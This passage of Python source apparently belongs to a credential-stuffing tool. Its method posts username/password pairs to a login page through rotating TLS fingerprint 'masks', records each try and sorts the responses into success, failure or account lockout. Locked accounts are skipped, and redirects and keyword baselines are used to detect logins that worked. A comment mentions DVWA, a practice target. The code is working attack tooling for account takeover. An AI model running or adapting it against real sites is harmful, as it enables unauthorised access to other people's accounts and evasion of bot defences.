            return True  # settled -- retrying with another TLS profile won't un-trigger a CAPTCHA

        if any(k in response_text for k in LOCKOUT_KEYWORDS):
            print(f"[*] [TRY] {user:15} | LOCKED_OUT ({status}) | Mask: {profile_name} -- "
                  f"account lockout message detected; skipping remaining passwords for this account.")
            self.results.append({
                "user": user, "pass": pwd, "status": status,
                "time": round((time.time() - start_ts) * 1000, 2), "result": "LOCKED_OUT",
            })
            self.locked_out_usernames.add(user)
            return True  # settled -- retrying with another TLS profile won't un-lock the account

        failure_words = ["incorrect", "invalid", "failed", "wrong",
                         "denied", "unauthorized", "bad credentials"]
        matched_failure_words = [w for w in failure_words if w in response_text]
        is_failure = bool(matched_failure_words)

        # Strong, URL-based success signal: curl_cffi follows redirects by
        # default, so `status` here is usually already the FINAL page's
        # status (200), not the original 30x -- resp.url is the one place
        # left that still shows whether we actually landed somewhere new.
        # This matters because a real, content-rich target's authenticated
        # page can legitimately contain one of the failure_words above
        # (security-themed copy, nav labels, disclaimers -- DVWA's own
        # dashboard is a good example) even though the login genuinely
        # succeeded. A same-origin navigation away from the login/target
        # URL is a much harder signal to fake by accident than a keyword
        # match against the whole page body, so it takes priority over the
        # keyword veto instead of being silently overridden by it.
        final_url = (getattr(resp, "url", "") or "").lower()
        login_url_tokens = ("login", "signin", "sign-in", "log-in", "auth", "error")
        # status < 400 guards against e.g. a 404/405/500 error page whose
        # resp.url happens to differ from `target` by nothing more than a
        # trailing-slash normalization -- without this a target with no real
        # login endpoint at all (every POST rejected) gets every attempt
        # misclassified as SUCCESS purely from that URL string mismatch.
        moved_off_login_url = (
            bool(final_url)
            and status < 400
            and final_url.rstrip("/") != target.lower().rstrip("/")
            and not any(t in final_url for t in login_url_tokens)
        )

        # Check for success signatures. Gated on divergence from the
        # known-wrong-credential baseline (see _capture_baseline) when one
        # is available -- a static keyword list alone has no per-target
        # ground truth for what THIS site's real failure response looks
        # like, and a content-rich failure page can legitimately contain
        # a word like "profile" or "welcome" in its nav/footer copy.
        # Exact-match comparison (not a length-delta threshold), same
        # reasoning rainbow_tester.py documents: short login-response
        # bodies make a percentage-based margin too loose to catch a real,
        # small per-outcome difference.
        diverges_from_baseline = (
            self._baseline is None
            or status != self._baseline["status"]
            or final_url != self._baseline["final_url"]
            or response_text != self._baseline["text"]
        )
        keyword_success = (status == 200) and diverges_from_baseline and any(
            x in response_text
            for x in ["success", "dashboard", "logout", "welcome",
                      "my account", "profile", "authenticated"]
        )
        # NOTE: deliberately no longer treats a bare 3xx status as
        # unconditional success (that was this exact module's original bug —
        # see TestCredentialStufferRedirectBounce). curl_cffi's session
        # follows redirects by default (allow_redirects=True), so `status`
        # here is normally already the FINAL page's status; a raw 3xx would
        # mean redirects genuinely weren't followed for some reason, and
        # trusting it unconditionally would misclassify a failure-bounce
        # (e.g. back to /login?error=1) as success again.
        is_success = (
            moved_off_login_url
            or (keyword_success and not is_failure)
        )

        res_str = "SUCCESS" if is_success else "FAILED"
        if is_failure and not is_success:
            print(f"    [Login] Failure keyword(s) matched: {matched_failure_words} "
                  f"(final url: {final_url or 'n/a'})")
        elif is_failure and is_success:
            print(f"    [Login] Note: failure keyword(s) {matched_failure_words} appeared "
                  f"on the response, but the final URL ({final_url}) moved off the login "
                  f"page, so this is still classified as a success.")
        print(f"[*] [TRY] {user:15} | {res_str} ({status}) | Mask: {profile_name}")

        self.results.append({
            "user": user, "pass": pwd, "status": status,
            "time": took, "result": res_str,
        })
        return True  # Handshake worked, no need to try other profiles

    def get_status(self):
        return {"processed": self.processed_count, "running": self.is_running}